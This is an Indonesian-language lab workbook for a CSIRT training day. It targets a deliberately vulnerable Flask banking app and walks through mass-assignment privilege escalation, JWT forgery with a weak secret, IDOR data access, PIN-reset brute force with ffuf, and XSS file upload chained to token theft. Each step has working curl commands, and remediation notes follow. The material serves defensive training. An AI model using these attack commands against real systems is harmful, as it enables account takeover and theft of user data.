# Skenario Praktikum 4 Modul — Gov-CSIRT Bank

**Gov-CSIRT Bank by Vuln Bank**

Target: **Gov-CSIRT Bank by Vuln Bank** (Flask + PostgreSQL) yang berjalan di `http://<host>:8085`.
Semua langkah di bawah sudah diuji pada instance lab.

> **Peringatan:** aplikasi ini sengaja rentan. Gunakan hanya di VM/lab terisolasi.
> Jangan pakai password atau data pribadi asli.

---

## Persiapan

| Item | Nilai |
|---|---|
| URL | `http://<host>:8085` |
| Admin bawaan | `admin` / `admin123` |
| Akun peserta | daftar sendiri lewat halaman **Daftar** |
| Tools | Burp Suite (Proxy, Repeater, Intruder) atau `curl`/`ffuf` |
| Token | JWT disimpan di `localStorage` setelah login |

Ambil token untuk keperluan `curl`:

```bash
BASE=http://127.0.0.1:8085
TOKEN=$(curl -s -H 'Content-Type: application/json' \
  -d '{"username":"peserta01","password":"Peserta123"}' \
  $BASE/login | python3 -c 'import sys,json;print(json.load(sys.stdin)["token"])')
```

---

## Modul 1 — RBAC / Privilege Escalation (60 menit)

**Tujuan:** mendapatkan hak `admin` dari akun biasa, lalu membuktikan akses ke fungsi admin.

### Skenario 1A — Mass assignment saat registrasi

Endpoint registrasi menerima field apa pun dan memasukkannya ke query `INSERT`.

```bash
curl -s -H 'Content-Type: application/json' \
  -d '{"username":"rbac01","password":"Pass1234","is_admin":true,"balance":500000}' \
  $BASE/register
```

Perhatikan respons:

```json
"debug_data": {
  "is_admin": true,
  "balance": 500000.0,
  "fields_registered": ["username","password","account_number","is_admin","balance"]
}
```

Login sebagai `rbac01`, lalu panggil fungsi admin:

```bash
RTOKEN=$(curl -s -H 'Content-Type: application/json' \
  -d '{"username":"rbac01","password":"Pass1234"}' $BASE/login \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["token"])')

curl -s -H "Authorization: Bearer $RTOKEN" -H 'Content-Type: application/json' \
  -d '{"username":"admin-dari-rbac","password":"Pass1234"}' \
  $BASE/admin/create_admin
```

**Kriteria lulus:** akun baru punya `is_admin: true` dan berhasil membuat admin lain.

### Skenario 1B — JWT secret lemah

Secret JWT ada di source (`secret123`), token tidak punya `exp`, dan `is_admin` dipercaya dari klaim.

```bash
FORGED=$(python3 -c '
import jwt
print(jwt.encode({"user_id":2,"username":"peserta01","is_admin":True},
                 "secret123", algorithm="HS256"))')

curl -s -H "Authorization: Bearer $FORGED" -H 'Content-Type: application/json' \
  -d '{"username":"admin-dari-jwt","password":"Pass1234"}' \
  $BASE/admin/create_admin
```

**Kontrol:** token normal (tanpa `is_admin`) harus ditolak `403 Akses Ditolak`.

**Remediasi:**
- Allowlist field registrasi; jangan pernah menerima `is_admin`, `balance`, `role`.
- Secret JWT acak minimal 32 byte, rotasi berkala.
- Validasi `alg`, `exp`, `iss`, `aud`; ambil role dari database, bukan dari klaim.
- Terapkan otorisasi di server untuk setiap endpoint admin.

---

## Modul 2 — IDOR / BOLA (60 menit)

**Tujuan:** mengakses objek milik pengguna lain tanpa izin.

### Skenario 2A — Profil pengguna lain

Endpoint `/api/v3/user/<id>` tidak memeriksa kepemilikan.

```bash
curl -s -H "Authorization: Bearer $TOKEN" $BASE/api/v3/user/1
```

Respons berisi `username`, `account_number`, `balance`, dan `is_admin` milik admin.

### Skenario 2B — Riwayat transaksi tanpa autentikasi

```bash
curl -s $BASE/transactions/ADMIN001
```

Endpoint ini tidak memerlukan token sama sekali. Coba juga akun peserta lain
(nomor rekening terlihat di respons registrasi/profil).

### Skenario 2C — Saldo akun siapa pun

```bash
curl -s $BASE/check_balance/ADMIN001
```

### Skenario 2D — Kartu virtual milik pengguna lain

1. Peserta A membuat kartu:

```bash
curl -s -X POST -H "Authorization: Bearer $TOKEN_A" -H 'Content-Type: application/json' \
  -d '{"card_limit":1000,"card_type":"standard","currency":"USD"}' \
  $BASE/api/virtual-cards/create
```

2. Catat `card_details.id` dari respons (misalnya `1`).
3. Peserta B (token sendiri) memanggil:

```bash
curl -s -X POST -H "Authorization: Bearer $TOKEN_B" \
  $BASE/api/virtual-cards/<id>/toggle-freeze
```

Tidak ada pengecekan pemilik kartu. Varian lain: `POST /api/virtual-cards/<id>/update-limit`
dengan body `{"current_balance": 999999}` — saldo kartu milik peserta A berubah menjadi
999999 tanpa otorisasi.

**Kriteria lulus:** mendapatkan data/aksi milik akun lain hanya dengan mengubah `id`
atau `account_number`.

**Remediasi:**
- Object-level authorization di setiap endpoint (`WHERE id = ? AND user_id = ?`).
- Jangan memakai identifier sequensial; gunakan UUID.
- Wajibkan autentikasi pada semua endpoint data.
- Jangan mengembalikan `account_number`/`balance` yang tidak diperlukan.

---

## Modul 3 — Rate Limiting (45–60 menit)

**Tujuan:** melakukan brute force PIN reset password karena tidak ada pembatasan.

### Langkah

1. Minta reset untuk akun target:

```bash
curl -s -H 'Content-Type: application/json' \
  -d '{"username":"target01"}' $BASE/api/v3/forgot-password
```

PIN 4 digit (`1000`–`9999`) dibuat dan disimpan tanpa limit percobaan.

2. Brute force PIN:

```bash
ffuf -u $BASE/api/v3/reset-password \
  -X POST -H 'Content-Type: application/json' \
  -d '{"username":"target01","reset_pin":"FUZZ","new_password":"Hacked123"}' \
  -w <(seq 1000 9999) -fr 'PIN reset tidak valid' -t 20
```

3. Jika berhasil, login dengan password baru:

```bash
curl -s -H 'Content-Type: application/json' \
  -d '{"username":"target01","password":"Hacked123"}' $BASE/login
```

**Kriteria lulus:** password akun target berubah tanpa pernah mengetahui PIN asli.

**Catatan:** login juga tidak punya lockout; bisa dicoba sebagai skenario tambahan.

**Remediasi:**
- Rate limit per akun + per IP, lockout setelah N percobaan.
- PIN 6–8 digit, berlaku singkat, sekali pakai, disimpan sebagai hash.
- Perbandingan constant-time, notifikasi ke pengguna, CAPTCHA setelah beberapa gagal.

---

## Modul 4 — File Upload Bypass (45–60 menit)

**Tujuan:** mengunggah file aktif (HTML/SVG) melewati validasi klien, lalu mengeksekusinya di browser.

### Skenario 4A — Upload HTML berisi JavaScript

```bash
printf '<html><body><script>alert(document.domain)</script>upload</body></html>' > evil.html

curl -s -H "Authorization: Bearer $TOKEN" \
  -F 'profile_picture=@evil.html;type=text/html' \
  $BASE/upload_profile_picture
```

Respons memberi `file_path`, misalnya:

```json
{"status":"success","file_path":"static/uploads/374789_evil.html"}
```

Buka `http://<host>:8085/static/uploads/374789_evil.html` — JavaScript dijalankan.

### Skenario 4B — Bypass validasi klien

Form hanya menampilkan `accept="image/*"`. Server tidak memeriksa ekstensi, MIME,
maupun isi file. Coba:

- `evil.svg` dengan `<script>` di dalamnya.
- `shell.php` (tersimpan, tetapi **tidak dieksekusi** oleh Flask — buktikan hanya
  tersimpan/terunduh).
- File besar tanpa batas ukuran.

### Skenario 4C — Rantai ke account takeover

Token disimpan di `localStorage`. Stored XSS dari file upload dapat membaca token
dan mengirimkannya ke host penyerang. Gunakan WebWolf/`nc` sebagai penerima.

**Kriteria lulus:** file non-gambar berhasil diunggah dan diakses dari webroot.

**Remediasi:**
- Allowlist tipe gambar, verifikasi magic bytes, decode/re-encode gambar.
- Nama file acak, simpan di luar webroot, sajikan dengan `Content-Disposition: attachment`.
- Batas ukuran, scan antivirus, CSP ketat, jangan simpan token di `localStorage`.

---

## Rubrik penilaian (100 poin)

| Modul | Bobot | Kriteria |
|---|---|---|
| RBAC | 25 | Mass assignment (15), JWT forgery (10) |
| IDOR/BOLA | 30 | Profil (10), transaksi (10), saldo/kartu (10) |
| Rate Limiting | 20 | Menemukan PIN target (20) |
| File Upload | 25 | Upload + akses file aktif (15), rantai XSS (10) |

Nilai: **≥85 A**, **70–84 B**, **55–69 C**, **<55 perlu pendampingan**.

---

## Alokasi waktu 1 hari

| Waktu | Modul |
|---|---|
| 08.00–08.30 | Briefing, aturan lab, pembagian akun |
| 08.30–09.30 | Modul 1 — RBAC |
| 09.30–10.30 | Modul 2 — IDOR/BOLA |
| 10.30–10.45 | Istirahat |
| 10.45–11.45 | Modul 3 — Rate Limiting |
| 11.45–13.00 | ISHOMA |
| 13.00–14.15 | Modul 4 — File Upload |
| 14.15–15.00 | Mini challenge / rantai serangan |
| 15.00–15.30 | Debrief dan remediasi |

---

## Reset lab

```bash
docker compose down
rm -f static/uploads/[0-9]*_* 2>/dev/null || true
docker compose up -d
```

Database berjalan di dalam container, jadi `down` menghapus data. Admin bawaan
(`admin`/`admin123`) dibuat ulang saat start.
